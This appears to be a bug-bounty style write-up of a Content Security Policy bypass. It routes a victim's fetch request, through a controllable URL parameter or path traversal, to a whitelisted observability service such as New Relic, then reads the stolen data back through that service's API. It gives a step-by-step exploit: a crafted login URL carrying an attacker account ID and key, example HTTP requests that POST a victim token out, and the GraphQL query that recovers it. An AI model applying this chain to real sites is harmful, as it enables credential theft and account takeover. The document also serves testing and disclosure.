# CSP Bypass via Whitelisted Third-Party Observability Service Data Exfiltration

## Overview

Strict CSP whitelists 3rd-party observability domain in `connect-src` (APM ingestion endpoint). Attacker redirects fetch/XHR via Client-Side Path Traversal, open redirect, or controllable URL param → POST sensitive data to whitelisted domain → retrieve via 3rd-party service's own API. No CSP violation — browser considers request compliant.

## Indicators of Vulnerability

- CSP `connect-src`/`default-src` includes observability/analytics (APM, error tracking, RUM)
- App JS reads URL from user input (`goto`, `redirect`, `callback`, `return_url`) → uses as `fetch()` target
- Same code path transmits sensitive data (session tokens, OAuth creds, PII) in body
- 3rd-party service exposes API allowing acct holder to read submitted payloads/error logs
- 3rd-party accepts auth via URL path/query, not headers

## Exploitation Methodology

### Step 1 — Extract and Enum CSP

```
curl -si https://target.example.com/ | grep -i content-security-policy

# APM domains to look for:
# New Relic:  *.nr-data.net
# Sentry:     *.ingest.sentry.io
# Datadog:    browser-intake-datadoghq.com
# Dynatrace:  *.live.dynatrace.com
```

### Step 2 — ID Controllable Request Destination

```javascript
// Pattern 1: URL param to fetch()
const goto = new URL(window.location.href).searchParams.get('goto');
fetch(goto, { method: 'POST', body: JSON.stringify({ token: authToken }) });

// Pattern 2: CSPT — path segment to base URL
const apiBase = window.location.pathname.split('/')[2];
fetch(`/api/${apiBase}/submit`, { body: sensitiveData });
```

### Step 3 — Construct Exfil URL

```
# New Relic BAM
https://bam.nr-data.net/v1/accounts/{ATTACKER_ACCOUNT_ID}/events
https://bam.eu01.nr-data.net/v1/accounts/{ATTACKER_ACCOUNT_ID}/events

# API key in URL path (critical when only URL is controllable)
https://bam.eu01.nr-data.net/v1/accounts/{ACCOUNT_ID}/events;Api-Key={LICENSE_KEY}
https://bam.eu01.nr-data.net/v1/accounts/{ACCOUNT_ID}/eventsApi-Key={LICENSE_KEY}
```

URL-encode `;` (`%3B`) so app's URL parser treats as pathname.

### Step 4 — Deliver Payload

```
https://target.example.com/login?goto=https://bam.eu01.nr-data.net/v1/accounts/12345678/events%3BApi-Key=NRAK-XXXXXXXXXXXX
# When victim authenticates, JS fires POST to New Relic w/ token in body
```

### Step 5 — Retrieve Exfiltrated Data

```graphql
{
  actor {
    account(id: ATTACKER_ACCOUNT_ID) {
      nrql(query: "SELECT payloadSample FROM NrIntegrationError LIMIT 1") {
        results
      }
    }
  }
}
```

`payloadSample` returns first ~100 chars of submitted JSON.

## Example Requests and Responses

```http
POST /v1/accounts/12345678/events;Api-Key=NRAK-XXXXXXXXXXXX HTTP/1.1
Host: bam.eu01.nr-data.net
Origin: https://target.example.com
# CSP allows — browser permits request

{"idsToken":"eyJhbGciOiJIUzI1NiJ9.victim-token","state":"xyz"}

---

POST https://api.newrelic.com/graphql HTTP/1.1
Api-Key: NRAK-XXXXXXXXXXXX

{"query": "{ actor { account(id: 12345678) { nrql(query: \"SELECT payloadSample FROM NrIntegrationError LIMIT 1\") { results } } } }"}

---

{
  "data": {
    "actor": { "account": { "nrql": {
      "results": [{ "payloadSample": "{\"idsToken\":\"eyJhbGciOiJIUzI1NiJ9.victim-token\",\"state\":\"xy" }]
    } } } }
  }
}
```

## Applicable Services

| Service | CSP Domain Pattern | Ingestion Endpoint | Data Retrieval |
|---------|-------------------|-------------------|----------------|
| New Relic | `bam.nr-data.net`, `bam.eu01.nr-data.net` | `/v1/accounts/{id}/events` | NRQL `NrIntegrationError` query |
| Sentry | `*.ingest.sentry.io` | `/api/{project_id}/envelope/` | Sentry Issues API |
| Datadog | `browser-intake-datadoghq.com` | `/api/v2/rum` or `/api/v2/logs` | Datadog Log Explorer API |

## Methodology for Testing

1. Extract CSP, list all `connect-src`, `default-src`, `script-src` domains
2. ID observability/analytics services in whitelist
3. Check controllable request destinations in JS — search `new URL()`, `fetch(`, `axios.post(`
4. Verify service accepts data: ingestion API responds 401/403 (route exists) vs 404 (absent)
5. Determine API key passable in URL path/query vs header
6. Confirm retrieval: submit test, query service error logs
7. Assess token/data length vs truncation (~100 char limit for New Relic)

## Key Takeaways

- CSP whitelist for observability domain ≠ low-risk — exfil channel when combined w/ controllable request destination.
- Attack requires no CSP violation: browser correctly permits since destination whitelisted.
- URL-path credential embedding (New Relic BAM) = critical enabler when header injection impossible.
- Data recovery from error logs (`NrIntegrationError.payloadSample`) = unintended but reliable exfil channel.
- Severity: P2 (stored credential theft → ATO).
